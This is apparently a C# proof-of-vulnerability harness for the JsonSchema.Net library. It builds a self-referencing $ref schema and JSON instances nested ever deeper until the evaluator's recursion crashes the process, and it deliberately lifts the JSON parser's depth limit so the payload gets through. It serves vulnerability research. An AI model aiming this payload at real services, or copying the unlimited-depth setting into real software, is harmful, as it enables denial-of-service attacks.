// PoV — JsonSchema.Net, recursive $ref. Uses the shared NuGet harness (ttt/nuget/Ttt.PovRunner):
// generate g(n), consume, one line per level until the consumer dies or the watchdog fires.
//
//   dotnet run                      escalate g(1), g(2), ...
//   dotnet run -- --emit ../input   rewrite the committed payloads
//
// Built from the .NET TTT finding for this loader (results/ttt-analysis.txt): the self-referential
// schema-node composite and its triggered Evaluate traversal reachable from JsonSchema.FromText +
// Evaluate. A schema whose node $ref's itself, validated against an instance nested n deep, makes the
// evaluator recurse once per level. (Same recursive-$ref payload family as the mvn erosb/networknt /
// pypi jsonschema instances of this name.)
using System.Text;
using System.Text.Json;
using Ttt.PovRunner;
using Json.Schema;

const string SchemaText =
    "{\"$ref\":\"#/$defs/node\",\"$defs\":{\"node\":{\"type\":\"object\"," +
    "\"properties\":{\"next\":{\"$ref\":\"#/$defs/node\"}}}}}";

// An instance object nested n deep under the "next" property.
static byte[] Generate(int level)
{
    var n = Math.Max(1, level);
    var sb = new StringBuilder();
    for (var i = 0; i < n; i++) sb.Append("{\"next\":");
    sb.Append("{}");
    for (var i = 0; i < n; i++) sb.Append('}');
    return Encoding.UTF8.GetBytes(sb.ToString());
}

static void Consume(byte[] data)
{
    var schema = JsonSchema.FromText(SchemaText);
    // Raise System.Text.Json's own parse-depth cap (default 64) so the payload reaches the schema
    // evaluator; otherwise we would only be measuring the JSON reader's depth guard, not the
    // recursive-$ref evaluation this instance targets.
    var opts = new JsonDocumentOptions { MaxDepth = int.MaxValue };
    using var doc = JsonDocument.Parse(Encoding.UTF8.GetString(data), opts);
    // Evaluate walks the instance against the recursive schema node, descending once per level.
    schema.Evaluate(doc.RootElement);
}

return BoundedRunner.Run(args, Generate, Consume, "recursive-ref-{0}.json");
